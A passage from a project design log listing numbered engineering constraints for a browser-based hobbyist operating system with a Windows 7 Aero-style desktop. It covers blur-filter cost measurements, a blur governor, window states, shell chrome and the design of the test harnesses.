    The manifest carries a per-row mode now — `0o555` for a program, `DATA_MODE` 0o444 for data —
    so the comment is true again and the shell answers **EACCES** at the prompt, which is where
    `bench/m10-data/shell.py --clip` asserts it. Not a privilege escalation (there is no privilege
    to escalate); a mount that lied about what it would run.
251. **A DATA-OBJECT FD IS NOT POLLABLE, AND `pollOne`'s FALLBACK SAID IT WAS ALWAYS READY.** The
    kind's `read` and `write` are -EINVAL by design, and `poll` reported `POLLIN | POLLOUT` through
    the arm meant for a regular file — so a program holding a clipboard fd and its window fd in one
    set (which is what an image view does) was told the clipboard was readable and refused on every
    read: a poll-then-read loop spins instead of parking. **POLLNVAL** and not 0, because 0 would
    park on an fd nothing will ever make ready.
252. **A REFUSED WRITE LEAVES NO PARTIAL PAYLOAD.** `src/abi.mjs` promises that an object nothing
    can carry is a refusal and not a short count — "the formats are a SET and a half-written image
    is not a smaller image" — and the libos's chunking loop was the one place that promise could be
    broken: sixteen 64 KiB chunks accepted and the seventeenth refused -EFBIG left a TRUNCATED
    bitmap readable under a format a receiver trusts. The loop replaces the format with zero bytes
    before returning the errno, because "present and empty" is a state `dataobj_get` already
    distinguishes from absent and cannot be mistaken for an image. Latent when it was found — every
    program here frees the object on a refusal — which is the kind of thing a critic is for.
253. **A REFUSAL IS A RESULT AND MUST BE REPORTED AS ONE.** Two paths in `src/bin/imgview.mjs`
    refused correctly and returned before appending their row, so a bitmap offered but never
    written, or one whose header lied about its size, produced NO row at all — and the page and the
    check both read `shown[0]`, so the failure arrived either as a missing row or as the PREVIOUS
    paste's row with the evidence pointing at the wrong object. Every path falls through to one
    `push` now.
254. **A CHECK MUST NOT GREP A LABEL THAT IS PRINTED UNCONDITIONALLY.** "a program reads the
    clipboard out of /proc/dataobj" matched the literal `clipboard:` — which `/proc/dataobj` prints
    even for an EMPTY slot, as `clipboard:\t-`. So the clause passed against a kernel holding
    nothing, which is precisely the world `--negative text-only` produces, and it sat in that
    control's HELD list. It greps the OFFER now (`paths,bitmap`), which is in that file only if an
    object carrying both formats is really on the clipboard — and the clause moved into the
    control's failed set, where it belongs. The same shape as constraint 226's lesson about
    asserting the invariant rather than the symptom.

## What M11 measured

Every figure in 255–259 was produced by `bench/m11-glass/probe.py` on **Chrome 157.0.8103.79**,
macOS Darwin 25.6.0, Apple M2 Pro, dpr 2, in both headless (`--disable-gpu`, SwiftShader) and headed
modes — stated because the two engines are different measurements and both were taken.

255. **FRAME-ONLY GLASS IS ONLY FRAME-ONLY AS FOUR SEPARATELY FILTERED STRIPS.** `backdrop-filter`
    filters the element's border box, so one glass node with an opaque client child painted over
    its middle hides the blur and saves none of it. Measured at 640×440: four strips (caption,
    left, right, bottom) filter **27,260 CSS px²** across 4 glass nodes, against **281,600** for
    the same window as one node — **10.33×**, and 531 windows to gap-04's ~58 M device-px wall
    against 51. The box figure reproduces gap-04's own measured "~51 windows of 640×440" exactly,
    which is what makes the ring figure trustworthy: one accounting over two geometries. So
    `docs/DECISIONS.md` D13's "~11× cheaper" is true of the ring and FALSE of the box, and
    constraint 49's requirement that a governor account the border box is satisfiable only in the
    ring geometry. The area has ONE definition, `ringArea` in `src/wm/aero.mjs`, which M12's
    admission controller MUST call rather than restate. The bill is four offscreen buffers and four
    filter passes per window instead of one, and **that is unmeasured at scale** — gap-04 found area
    to be the predictor and layer count free up to 60 layers, where four strips at 52 windows is
    208. `designs/REVIEW-FINDINGS.md` §3.
256. **A MONOTONIC GRADIENT DOES NOT DISTINGUISH A BLUR FROM A STEP, SO IT MUST NOT BE THE
    ASSERTION.** `PLAN.md` §5 specifies M11's proof as a monotonic gradient across a backdrop seam.
    Measured, A HARD STEP IS MONOTONIC: the bare seam, a `blur(0px)` control, a
    `backdrop-filter: none` control and a severed blur chain all report a monotonic rise, so the
    assertion is satisfied by every one of its own negative controls — constraint 39's defect under
    a new name. The figure that separates them is **concentration**: the share of the whole
    transition falling between one adjacent pair of samples. Measured: glass 0.078 headless and
    0.077 headed, `blur(0px)` 0.963, `none` 0.982, severed 0.982, bare seam 1.000. `transition` in
    `scripts/png.py` is its one definition, imported by both the bench and the suite.
257. **`backdrop-filter: none` IS THE WRONG NEGATIVE CONTROL FOR GLASS; `blur(0px)` IS THE RIGHT
    ONE.** Removing the property also removes the isolated group the `plus-lighter` layers blend
    into, so it moves the sampled pixel for a reason unrelated to blurring — (31,46,71) measured in
    `designs/REVIEW-FINDINGS.md` §8 — and it cannot keep the active/inactive brightness remap,
    because the remap IS a term in the filter. `blur(0px)` keeps the isolation, the brightness and
    the remap and cuts only the standard deviation: measured, it moves ONE expectation where `none`
    moves seven. Both are registered in `scripts/check.py`, because the comparison is the finding.
258. **AERO'S AFTERGLOW TERM IS NOT EXPRESSIBLE IN CSS AND IS APPROXIMATED AS A FLAT CONSTANT.** The
    term is `luminance709(blurredRGB) * afterglowRGB`, which depends on the blurred backdrop's own
    luminance; `backdrop-filter` yields one filtered copy and a `plus-lighter` sibling layer sees a
    colour, never the pixels beneath it. A second backdrop-filtered node would give a desaturated
    copy, but its backdrop would be the FIRST node's output rather than the desktop, so the layering
    is wrong and the cost doubles. The afterglow and colorization terms are therefore summed into
    one additive layer — exact under that approximation, since Windows 7 uses the same Sky colour
    for both. What is lost: glass over a bright backdrop should afterglow more than glass over a
    dark one, and does not. `ADDITIVE_ALPHA` in `src/wm/aero.mjs` carries the derivation.
259. **A VIEWPORT-ANCHORED HIGHLIGHT VARIES ACROSS A SAMPLE BAND ON ITS OWN, AND CAN SATISFY A BLUR
    ASSERTION BY ITSELF.** Aero's specular streak is monitor-anchored, so it is a
    `background-attachment: fixed` gradient — which means it has a horizontal gradient of its own
    across any band sampled through it. Found by `scripts/check.py --negative flat-desk`: over a
    FLAT desktop, where there is nothing to blur, the spread assertion still HELD because the
    highlight supplied the ramp. A glass pixel check therefore needs a SPAN assertion as well as a
    spread one, and the span is what couples it to the seam. `--prove-failure` cannot find this: an
    assertion over a constant still inverts and still fires. This is constraint 50's trap
    reappearing inside the check written to satisfy constraint 50.
260. **AN AUTHOR `display` DECLARATION DEFEATS THE `hidden` ATTRIBUTE, AND A SKIN IS WHERE THAT
    BITES.** `[hidden] { display: none }` lives in the UA stylesheet, so any author rule setting
    `display` on the same element wins. M11's `.title-box { display: grid }` therefore offered M7's
    End Process affordance on every healthy window from the moment the skin existed — the escape
    hatch for a wedged process, permanently visible and so meaningless. **M7's own check could not
    see it**: `src/wm/window.mjs` sets the attribute correctly and M7 asserts on exactly that, and
    M7's page is unskinned, so it asserts on a frame the rule never touches. A visibility assertion
    MUST read the COMPUTED style, never the attribute, and a skin MUST restate
    `[hidden] { display: none }` for any element it gives a `display` to. Found by looking at a
    screenshot of the real desktop, which is also the lesson: `bench/m11-glass/shell.py`.
261. **A CONTRAST RATIO MUST LINEARIZE BEFORE IT DIVIDES, OR IT IS NOT WCAG'S AND IS GENEROUS.**
    Feeding gamma-encoded luma into `(L1 + 0.05)/(L2 + 0.05)` overstates contrast by enough to
    cross the threshold it is checked against: a glyph/halo pair at luma (128, 0) reads 11.0:1
    unlinearized and 5.3:1 correctly, and (255, 128) reads 2.6:1 against 1.8:1 — both straddle AA's
    4.5. `_relative_luminance` in `scripts/png.py` applies the sRGB transfer function, and names the
    weight-then-linearize approximation it still makes. Correcting it also sharpened a control:
    `--negative no-halo` moves only the BRIGHT side of the seam, because white glyphs over the dark
    half have adequate contrast unaided (6.0:1) and over the bright half have none (1.3:1) — which
    is the argument for the glow, stated by a measurement instead of by assertion.
262. **A SIGNED `max` OVER A DIFFERENCE SERIES IS A HOLE IN WHATEVER GATE READS IT.** M11's
    `concentration` is `largest jump / span`, and taking `max(jumps)` rather than
    `max(abs(jumps))` returns a negative number for any band whose luminance falls left to right —
    which then satisfies `concentration <= threshold` unconditionally. Half of all possible sample
    runs passed the gate by construction, and which direction a seam ramps is a fact about which
    side of it the sample started rather than about whether anything blurred.
263. **A CLICK ON A DISABLED CONTROL DISPATCHES NOTHING, SO AN ASSERTION AFTER ONE CANNOT FAIL.**
    `HTMLElement.click()` returns early for a disabled form control, so "the box did not move after
    clicking minimize" was true however the buttons behaved. A caption button's inertness MUST be
    driven as REAL input — a press, movement and a release — because that is the gesture that can
    move a window and the one that tests whether the press falls through to the caption underneath.
    Shown capable of failing with `pointer-events: none` on `.title-box`: the drag moved the window
    by exactly its own vector. Constraint 40's rule for windows, applied to a button.

## What M12 measured

264–268 were produced by `bench/m12-governor/probe.py` and `probe.mjs`; the sweep's rows are in
`bench/m12-governor/results-swiftshader.json`, named by engine so a software-rasteriser frame time
cannot be quoted as an Aero one. **The frame-rate figures
are SwiftShader at 60 Hz, not Aero**, and are quoted only as ratios at equal area — see 266.

264. **CONSTRAINT 49's OWN KILL GATE CANNOT FIRE AGAINST THE GEOMETRY THAT SHIPPED, AND THIS IS THE
    SECOND TIME THAT GATE HAS BEEN MIS-SIZED.** 49 and `PLAN.md` §5 both size it at "52 glass
    terminals at 640×440 (53.7 M device px)", which is BOX accounting — one filtered node per
    window. Under M11's four-strip ring (constraint 255) a 640×440 window filters 109,040 device px
    at dpr 2, so 52 of them are **5.7 M, 10% of the 45 M budget**, and reaching it needs **413
    windows** against `WIN_CAP` 32 per process. The first mis-sizing was the 4× dpr error recorded
    in `docs/DECISIONS.md` §Corrections, which made the gate predict red while being structurally
    green; this one has the same shape and the same cause — **a gate sized from an arithmetic
    rather than from a run.** A kill gate MUST be derived from the geometry that ships, and a
    milestone whose gate is unreachable MUST assert that fact instead of pretending to test it.
265. **THE BLUR BUDGET DOES NOT BIND ON ANY REACHABLE DESKTOP UNDER RING GLASS, AND THAT IS A
    CONSEQUENCE OF THE GEOMETRY RATHER THAN OF THE THRESHOLD.** A ten-window desktop is 1.09 M
    device px, 2% of `BLUR_OFF_AT`. The governor is still built, armed and exercised — the same
    shape as `SURFACE_BUDGET_PX`, which also refuses nothing in normal use — but its degrade branch
    is reachable only through a lowered budget, so the bench-boot hook is load-bearing for the
    proof rather than a convenience. A refusal path nothing can reach is a refusal path nobody has
    seen work.
266. **FILTER PASSES ARE FREE TO ~208 AND COST BEYOND ~800, AT FIXED AREA.** gap-04 concluded "the
    predictor is area, not layer count: 60 windows at 35 M is free" while varying both together,
    and M11's four-strip ring pays four filtered boxes per window where gap-04's paid one — 208 at
    52 windows, which `MILESTONES.md` M11 recorded as owed. Holding the filtered area fixed at
    5.7 M device px and changing only the number of boxes: 52 → 29.3 fps, 104 → 30.0, 208 → 28.0,
    832 → 13.8, 1664 → 8.4. So the ring's 4× pass multiplier costs nothing at any window count the
    caps allow, and gap-04's conclusion stands with its range extended. **Nothing accounts passes**,
    which is recorded rather than guarded because 200 windows would be needed to reach the knee.
267. **NO FRAME-RATE FIGURE IS OBTAINABLE IN THIS ENVIRONMENT, SO M12's FPS GATE IS RECORDED AS
    UNMEASURABLE RATHER THAN ANSWERED.** `scripts/check.py` runs `--headless=new` with
    `--disable-gpu` and SwiftShader, pinned at **60.0 fps** — against the 120 Hz gap-04 measured,
    and constraint 36 itself notes a 60 Hz panel has twice the per-frame budget. A headed window
    driven through CDP is throttled to **8.9 fps**, because Chrome will not paint a window it
    believes occluded, and `Page.bringToFront` hangs on a window nothing can focus. A harness that
    cannot reach its subject MUST say so: `bench/m12-governor/probe.py` labels every row with its
    engine and its verdict refuses to conclude unless it ran headed. The validation that the
    harness measures the right thing is that its 20 ms main-thread stall control reads 49.2 fps
    against gap-04's 49.3.
268. **A WINDOW'S BACKDROP IS THE WINDOW BENEATH IT, SO A GLASS PIXEL CHECK MUST STAGE ITS
    WINDOWS.** `backdrop-filter` filters what is behind the element, and windows cascade — so a
    caption over another window's OPAQUE CLIENT AREA filters white plastic, not the desktop.
    Measured: both of M12's sampled bands came back uniform at span 0.86 luma, and the proof failed
    for a reason that had nothing to do with its subject. A check comparing a glass caption against
    a flat one MUST place both over bare desktop — stacked rather than cascaded, straddling one
    seam — and MUST assert that placement rather than assume it. The reference band has the same
    hazard in reverse: "near the bottom of the desktop" sampled the Aero background below the seam
    element and read span 0.0, so the band is located by `elementFromPoint` and not by arithmetic.
269. **HYSTERESIS IS ONLY NEEDED WHERE THE ACTION CHANGES THE MEASURED INPUT, AND A GOVERNOR
    SHOULD BE BUILT SO IT DOES NOT.** M12's first governor summed the ring area of the windows that
    still had glass, so flattening one lowered the input, which re-admitted it, which raised the
    input again — and two edges were then genuinely required to damp the loop. Summing the
    **all-glass** cost instead makes the input independent of the action: the keep-set is a pure
    function of (stack, costs, budget), the governor settles in one pass, and the band between the
    two edges cannot change which windows are flat. The loop was the defect, not the absence of
    damping. **Two consequences that are easy to get wrong in the other order:** a restore edge
    below the budget creates a STUCK STATE, because a single window whose own cost exceeds that
    edge can never be re-admitted (`0 + c > 0.8c` for every c) — measured twice, once as three
    captions staying flat after four windows closed and once as both staged windows flat; and a
    `no-hysteresis` negative control against the corrected accounting **breaks nothing**, so it was
    replaced by `--negative stale-costs`, which restores the loop and is the defect that is really
    there. `CLAUDE.md`'s rule that a threshold on a continuous input gets hysteresis stands — this
    is the prior question of whether the input is continuous in the governor's own output.
270. **AN ADMISSION CONTROLLER MUST RE-RUN ON A RESTACK, NOT ONLY ON AN AREA CHANGE.** M12's
    governor ran on create, on the page's geometry report and on destroy — every event that changes
    the AREA, which is what constraint 49 asks for — and not on a raise, which changes only the
    ORDER. So a window the user clicked to the front stayed flat while a window now beneath it kept
    its glass: the exact outcome `--negative top-first` exists to detect, reachable in the shipped
    path with no control enabled. The fix is structural rather than a fourth hook: the keep-set is
    recomputed from the top of the stack on every run, so the flat set follows the order by
    construction and a raise needs only to call the governor. A governor that walks its own
    previous flags cannot express a swap.
271. **A WINDOW'S SHOW STATE IS THE KERNEL'S AND ITS GEOMETRY IS THE PAGE'S, AND THE RESTORE BOX
    GOES WITH THE STATE.** M14 added `WIN_SET_STATE` (`WST_NORMAL | MIN | MAX | SNAP_L | SNAP_R`),
    and the division is `WIN_SET_BOX`'s: a maximized window fills the WORK AREA, which is the
    desktop minus whatever the shell has taken off it — a fact only the page has — so the page lays
    the frame out and reports the box through `win-geom` like every other box, while the kernel
    records WHICH state, WHO is the desktop, and WHERE a docked window came from. The kernel has to
    own the state for three reasons that are not aesthetic: minimizing changes the blurred area and
    constraint 49's admission controller is over that area; a desktop window's place at the bottom
    of the stack is the z-order, which is the kernel's (226); and "there is one desktop" is a
    uniqueness two processes that cannot see each other have no way to agree on. **The restore box
    is the kernel's for a measured reason**: the page is a renderer that may be re-laid-out at any
    moment (`WinHost.relayout`), so a restore point living only in the page comes back wrong after
    one. And restoring a MINIMIZED window must give back what it WAS — Win32's `SW_RESTORE` — so
    `setState` answers the state it SETTLED ON rather than the one it was asked for.
272. **A MAXIMIZED WINDOW FILLS THE WORK AREA, NOT THE SCREEN, AND RESERVING THE STRIP MUST
    RE-CLAMP WHAT IS ALREADY THERE.** A window covering the taskbar is a window a user cannot get
    out from under: there is no keyboard route to the Start orb in this system, so the bar being
    reachable is the only way back. `WinHost.reserve` therefore calls M13's `relayout`, because a
    maximized window laid out before the shell appeared is laid out against a desktop that no
    longer exists. `--negative no-workarea` is the world where it does not.
273. **A SNAP THRESHOLD IS A PAIR, AND THE TWO GESTURES RELEASE ON DIFFERENT MEASUREMENTS.** Snap
    ARMS at 1 px of pointer-to-edge and a snapped window RELEASES after 20 px of drag-out; a
    MAXIMIZED window releases after 50 px of HORIZONTAL movement alone. The pair is constraint 39's
    rule applied to a pointer — with one threshold a window snapped at the edge un-snaps on the
    next motion sample and flickers for as long as the button is held — and the second measurement
    is not a stricter version of the first: a maximized window's caption is at the top of the work
    area, so a user reaching for it drags downward constantly and a total-distance rule would
    un-maximize on every brush. Both edges of both thresholds are driven with a real pointer
    (`www/m14.html` proof 1), and `--negative no-snap-hysteresis` collapses the release onto the arm.
274. **A WINDOW WITH NO FRAME ON SCREEN FILTERS NOTHING, SO THE BLUR GOVERNOR MUST CHARGE IT
    ZERO.** Two windows have no frame: a MINIMIZED one is not rendered, and the DESKTOP has no
    caption or ring by definition. Charging either is constraint 49's under-read arrived at from
    the other side — an accounting of a ring nobody renders — and it would make a desktop full of
    minimized windows take the glass off the one in use. This is also what closes M12's own open
    item: it recorded that nothing had ever driven a minimize through the governor, so the claim
    that constraint 49's event list was covered rested on the shape of the ABI rather than on a
    run. `www/m14.html` proof 3 is the run, and it asserts the governor's input dropped by exactly
    the minimized window's ring.
275. **THE SHELL IS PAGE-SIDE CHROME AND ITS CONTENTS ARE A PROCESS'S PUBLISHED ROWS.** The
    taskbar, the start menu, a jump list and the desktop's icons are rendered by the page, and the
    reason is arithmetic rather than convenience: a display list has no text op and no image op
    (`src/abi.mjs` `DL_*`), and a `WEV_POINTER` is only delivered while a button is down — so a
    process-drawn Superbar could have neither labels nor hover, and a rubber band is not
    expressible as a stream of filled rectangles. What keeps that honest is `win_items`: a window
    publishes rows, each flagged for where it appears, and activation returns as `WEV_ITEM` with an
    INDEX the kernel validates against the list it holds. So the desktop's icons are a process
    reading the filesystem, and `--negative no-items` — the kernel accepting a list and discarding
    it — is the run that tells that apart from a page drawing a hard-coded menu. **The second,
    separately-gated management endpoint `docs/research/09-hobbyist-os-actions.md` §4 requires is
    therefore not needed here**, and that is a conclusion rather than a shortcut: a taskbar needs
    cross-process window enumeration no ordinary client may have, and the page already holds every
    window's frame because `win-create` built it. A taskbar as a PROCESS would need the endpoint.
276. **A PAGE-RENDERED STRING THAT CAME FROM A PROGRAM MUST BE SET AS TEXT, NEVER AS MARKUP.** M14
    put program-supplied strings into page chrome in four new places — a taskbar button's label, a
    jump-list row, a start-menu row, a desktop icon's caption — and each one is a window title or
    an item label a process chose. `textContent` is the whole of the defence, and the icon beside
    it is drawn from an integer id precisely so that no program ever supplies markup
    (`src/wm/icons.mjs`). A row's label is also bounded at `WITEM_LABEL_MAX` and its list at
    `WIN_ITEM_CAP`, because a shell has to lay it out.
277. **THERE IS ONE DESKTOP, IT LIVES AT THE BOTTOM OF THE STACK, AND IT IS NOT A WINDOW A USER CAN
    MOVE.** `WROLE_DESKTOP` is refused with -EBUSY while another live window holds it, and refused
    with -EINVAL for a window with an owner — the owner chain exists so a dialog rides above its
    owner, and the desktop is the one window nothing may ride above. A raise on it is a no-op
    rather than a refusal: the page posts `win-raise` for every frame a pointer lands on, so
    without that a click on the wallpaper would bury every window on screen. It has no show state
    (minimizing the thing every other window sits on is not a gesture with a meaning), no drag and
    no resize, and its geometry is the work area rather than anything a process asked for.
278. **AN ICON SET MUST BE REDRAWN, AND THE DRAWING BELONGS TO THE PAGE WHILE THE CHOICE BELONGS TO
    THE PROGRAM.** Constraint 37 forbids shipping Microsoft's icons; what crosses the ABI is
    therefore a `WICON_*` ID, chosen by a program from a closed dense table, and the vector drawing
    for each lives in `src/wm/icons.mjs` with a self-test that refuses an id the table declares and
    the drawings do not cover. A program that named a FILE instead would be asking the shell to
    load an image from the filesystem on its behalf, which is a capability nothing needs. What is
    reproduced is the GRAMMAR of the Aero style — 3/4 perspective, a light edge on top, a vertical
    gloss, a 1 px darker outline, saturated accents on a desaturated body — which is observable and
    is not anybody's property.
279. **A DRIVEN GESTURE IS NOT THE GESTURE A HAND MAKES, AND THE DIFFERENCES MUST BE MEASURED
    RATHER THAN ASSUMED.** `bench/m14-shell/input-probe.py` records every DOM event
    `Input.dispatchMouseEvent` really delivers, and three of its rows decided code. **A pointer
    capture retargets the compatibility mouse events**: with a capture taken in `pointerdown`,
    `click` and `dblclick` are dispatched at the CAPTURING element rather than at what is under the
    pointer — so a desktop icon's double-click arrived at the icon VIEW, `closest('.desk-icon')`
    was null, and a gesture that landed squarely on an icon activated nothing while the view's own
    counters read two clicks and zero activations. A handler that needs to know WHAT was hit must
    fall back to a coordinate hit test. **On macOS a Ctrl-click is the secondary click**: it
    delivers `contextmenu` and no `click` at all, so a multi-select gesture driven with `ctrlKey`
    selects nothing and opens a menu — the desktop accepts Meta beside Ctrl and the driver sends
    Meta. **A right press delivers both `pointerdown` with `button === 2` and `contextmenu`**, which
    is the opposite of what this probe was written to confirm: the jump list's real defect was a
    DRIVER that sent a left button for a gesture named `rightclick`, and the measurement is what
    separated "the browser does not deliver this" from "we never sent it". A harness that cannot
    tell those apart will blame the product.
280. **A RESTORE POINT IS CONSUMED BY THE RETURN IT PAYS FOR, AND A SIDE THAT PLACED A WINDOW
    ITSELF MUST NOT BE OVERRULED BY THE ANSWER.** M14's show state keeps the box a docked window
    goes back to (constraint 271), and the first version kept it for ever: the page applies whatever
    box a `win-show` carries, so a window that was maximized, restored, DRAGGED and then minimized
    came back to where it had been two gestures earlier — and because the page reports the box it
    settled on, the kernel recorded the wrong place too. The box travels with the post that uses it
    and is cleared behind it. The same assignment fired mid-drag, because an undock places the frame
    under the pointer and then asks for NORMAL, so the answering post moved the window out from
    under the hand: the page marks a geometry it placed itself and the next state change leaves it
    alone. **The general form: a state machine that hands out a value must say when the value is
    spent, and a protocol where both sides may place a thing needs a way to say which one did.**
281. **A WINDOW'S CONTENT MODE CHANGES ONCE, AND THE DESKTOP ROLE IS PART OF THAT RULE RATHER THAN
    AN EXCEPTION TO IT.** `win_surface` already answers -EINVAL to a `write(2)` after a surface
    exists, because two renderers for one window's inside is two places the same pixel can come
    from. Taking `WROLE_DESKTOP` replaces the text widget with an icon view, and nothing can put a
    terminal back — so giving the role up left a window with a desktop's insides, no keyboard and a
    place at the bottom of the stack. The role is one-way, -EINVAL in reverse. **And a forced state
    change must be ANNOUNCED**: the role makes a minimized window normal, and the page writes its
    own copy of the state only from a `win-show`, so without the post the frame stayed hidden while
    the kernel believed otherwise — unrecoverable, because a desktop refuses a state change.
282. **A PUBLISHER TRUNCATES, AND A LIST PUBLISHED WHOLE MUST BE COMMITTED WHOLE.** `WITEM_LABEL_MAX`
    is 64 bytes and `WIN_ITEM_CAP` is 64 rows, and `win_items` refuses a list that exceeds either —
    so one 65-byte filename on the desktop made every icon, every start-menu row and every jump-list
    command disappear at once. The publisher is the side that knows what a row is FOR, so it is the
    side that shortens the label and caps the list, and the cut must be reported rather than silent.
    **And the publisher's own array must not be replaced until the kernel has accepted the list**:
    `WEV_ITEM` carries an index, so a refused publish that left the two sides holding different
    lists would have a validated index address the wrong row.
283. **THE PAGE AT THE OBVIOUS URL MUST BE THE PRODUCT, AND A HARNESS MUST SAY THAT IT IS ONE.**
    `www/m14.html` ran its proofs by default and put the desktop behind `?live=1`. The proofs stage
    their own fixture windows and then block in `gestureAsker` waiting for a driver, so a person who
    opened the obvious URL got windows nobody asked for, caption buttons belonging to a sequence
    halfway through, and `Error: nothing performed the … gesture` sixty seconds later. Three defects
    were reported off that page and none of them was a defect: minimize works, an icon launches a
    program, and the half-white backdrop is `#seam`, which the live path hides. The default is the
    desktop now and `?proofs=1` is the harness's to ask for. **And the general half: any page that
    blocks on a gesture must SAY SO on itself.** A page waiting for input it cannot generate is
    indistinguishable from a broken one, so after 2,500 ms `gestureAsker` paints a banner naming the
    gesture and the URL that gives the product — removed the moment anything drives it, so a driven
    run never shows it.
284. **A DROPPED DESKTOP ICON TAKES THE NEAREST FREE CELL, AND THE CELL-TO-PIXEL MAP HAS ONE
    DEFINITION.** Icons laid out on a grid and dropped on a pixel is a pile. `#cellAt` is the
    declared inverse of `#boxFor` — the relationship `surface.mjs` states between `clientAt` and
    `pointAt` — which is what makes a drop land exactly where the auto-layout would have put it;
    a second copy of that map is how a dragged icon comes to sit a few pixels off its neighbours'
    column. The arrangement holds a CELL and not a pixel, so a resized desktop re-lays it out
    instead of stranding an icon off the edge. **Snapping makes stacking reachable**, because before
    it a dropped icon sat between cells and never exactly on one: so the dragged cells are reserved
    before anything is laid out, and the drop takes the nearest FREE cell rather than the asked-for
    one. The old clause asserted the icon arrived at exactly `+160,+90`, which is a statement about
    the POINTER and true of a view with no grid at all — the delta is 173x61 against an 86x88 cell
    now, so a drop that kept its own pixel cannot land on a cell by arithmetic accident.
285. **A PANEL'S WIDTH IS DERIVED FROM WHAT IS IN IT, PER KIND.** `.shell-popup`'s `max-width: 320px`
    is right for a menu row and wrong for a 208 px thumbnail: a group of two laid out 422 px of
    content inside a 218 px panel, and `overflow: visible` painted the second thumbnail OUTSIDE the
    glass — a bare white canvas on the desktop with no panel behind it, which is how it was
    reported. Measured at 1320x900: cell 2 at x=434 in a panel spanning 220..438, and 432 px wide
    with both inside after. The cap is derived from `THUMB_W` and `THUMBS_PER_ROW` and the strip
    wraps beyond it. **And a preview at that size must be RECOGNISABLE rather than legible**: nine
    lines of 9 px text on a near-white fill reads as a blank rectangle, so a text window's
    thumbnail is drawn as a miniature window — a caption strip in the same blue, its title, and the
    text below as the texture it becomes at this scale.
286. **AN OUTLINE CARRIES ITS OWN CONTRAST, IN TWO TONES.** A near-white 2 px border is crisp over a
    dark desktop and invisible over a light one, which is the snap ghost and the rubber band over
    any pale wallpaper. Pairing the light ring with a dark one outside it means whichever tone the
    backdrop swallows, the other shows. The same argument as constraint 50's about glass: an edge
    that borrows the backdrop's contrast has none of its own.
287. **AN INTERACTIVE DRIVER OPENS A WINDOW AND ENDS WHEN IT IS CLOSED, AND BINDS AN EPHEMERAL
    PORT.** `bench/m7-win/drive.py --live` is the command `CLAUDE.md` advertises as "the Windows 7
    desktop, in a real Chrome, left open to type into". It took `cdp.Browser()` at its default,
    which is HEADLESS, so it opened no window at all and then span for 300 s waiting for a terminal
    state a live page never reaches. It also spawned `scripts/serve.py --port 8711` with both
    streams sent to DEVNULL, so a port already in use arrived as a blank page with no message —
    and 8711 appeared in no document while `scripts/serve.py` alone serves 8000, which reads as a
    contradiction and was reported as one. `bench/m10-data/shell.py` and `bench/shell-reports/
    repro.py` both claimed 8717. Every driver binds `serve.Server` in process on port 0 now and
    prints the URL. **A session that exists to be used ends when the person using it closes it**,
    never after a guess at how long that is.
288. **AN INLINE PAGE MODULE NEEDS A PARSE GATE, BECAUSE THE BROWSER HARNESS CANNOT NAME ONE.** A
    `const` that shadowed a binding fifty lines above it in `www/m14.html` took `scripts/check.py
    --only m14` **420 seconds** to report, as BROKEN with `never became true within 420.0s`: the
    page threw before it rendered, and a harness can only wait for a state that will never arrive.
    `scripts/check_pages.py` extracts every `<script type="module">` and runs `node --check` over
    it in about a second — the same argument `CLAUDE.md` already makes for `node -e "import(…)"`
    over a worker, applied to the half of the code that lives in HTML and that no file-based tool
    reads. It parses and does not execute, which is exactly the class of failure that is most
    expensive to find any other way.
289. **A WINDOW THAT OPENS ON THE DESKTOP'S ICON COLUMN MAKES THE DESKTOP STOP WORKING, AND IT
    LOOKS LIKE NOTHING ELSE.** `git show 21ccf39:bench/m25-grid/iconview.mjs` fills cells down the FIRST COLUMN before
    starting the second, which is Windows 7's own order — so the icons occupy roughly x 8..94 from
    the top down. `term` created its window with no x or y at all, which is 0,0, and `files`,
    `editor` and `paint` each asked for x:40. Measured in Firefox with `elementFromPoint`: after
    opening one thing, **4 of 4 icons answered `window:Terminal` instead of their own icon**, so
    the next double-click hit the new window and did nothing. Twice reported as "I'm unable to open
    anything", and the second report came after a fix that was about something else entirely.
    **`elementFromPoint` AND NOT A RECTANGLE OVERLAP is what has to be asserted**: what decides
    where a double-click lands is the hit test. `WIN_ORIGIN_X`/`WIN_ORIGIN_Y` in `src/libos/std.mjs`
    is the one definition of a corner clear of the column — userland's, beside `iconForPath`,
    because the kernel knows nothing about icons (D39) and a program picks its own geometry.
290. **A MENU ROW THAT LAUNCHES A PROGRAM WITH NO WINDOW DOES NOTHING, VISIBLY.** Most of
    `/usr/bin` writes to stdout and owns nothing — `cat`, `ls`, `grep`, `wc` — and the start menu
    lists every program in the directory on purpose, because a menu that hid what a reader can run
    would disagree with the filesystem. Spawned bare, those rows started a process that wrote to a
    stdout nobody was showing and exited: 20 of 26 rows appeared broken. So the DEFAULT IS
    INVERTED — a row for a program not in `OPENS_OWN_WINDOW` runs it inside a terminal
    (`term --run <name>`), which is what Windows 7 does with a console program. **It is an
    allowlist and not a denylist**: a new program gets a terminal until someone says it draws its
    own window, and the cost of that default being wrong is a spare terminal rather than a row that
    silently does nothing. `--run` writes to the PTY MASTER after the first output, never an exec:
    the master is the input side, so the line discipline echoes the command and the reader is left
    at a live prompt instead of looking at a dead window.
291. **TWO WINDOWS ON THE SAME CORNER ARE ONE WINDOW A READER CANNOT SEE.** Programs name their own
    geometry and several name a CONSTANT, so a second `files` landed exactly on the first and was
    indistinguishable from a launch that never happened — reported as "a double-click on a folder
    does nothing". `WinMgr.#cascade` steps a new window down-right by `CASCADE_STEP` while its
    top-left corner matches a live, floating, non-desktop window's. The kernel is where this can
    live because it is the only side that knows every window. **The rule is deliberately narrow**:
    an EXACT corner collision steps, a mere overlap does not — overlapping is what windows do, and
    a manager that spread them out would be deciding a layout nobody asked for. A minimized or
    docked window is not stepped off, because it is not where its box says it is, and neither is
    the desktop, which is at 0,0 and would push every window off it.
292. **FIREFOX CAN BE DRIVEN WITH REAL INPUT, AND THE CLAIM THAT IT CANNOT WAS COSTING MILESTONES.**
    `bench/m7-win/firefox.py` opens "Mozilla removed CDP, so there is no driver", and that was
    true of CDP and is no longer true of Firefox: **156 speaks WebDriver BiDi**, over a WebSocket,
    with `input.performActions` delivering events that carry `isTrusted === true` — verified by
    `scripts/bidi.py`'s own self-test. The endpoint is `--remote-debugging-port`, the path is
    `/session` and not `/`, and the handshake must carry NO `Origin` header or Firefox refuses it.
    The gap it closes is the whole class constraint 40 names: a screenshot cannot tell an inert
    frame from a working one, so five milestones shipped defects that a person found by hand
    (175, 206, the dpr-1 blur band, 264, and 289). `bench/m14-shell/firefox-drive.py` is the gate,
    and `--prove-failure` parks a window on the icon column to show it can fail — in that world
    every double-click reports opening nothing, which is the reader's own report reproduced on
    demand.
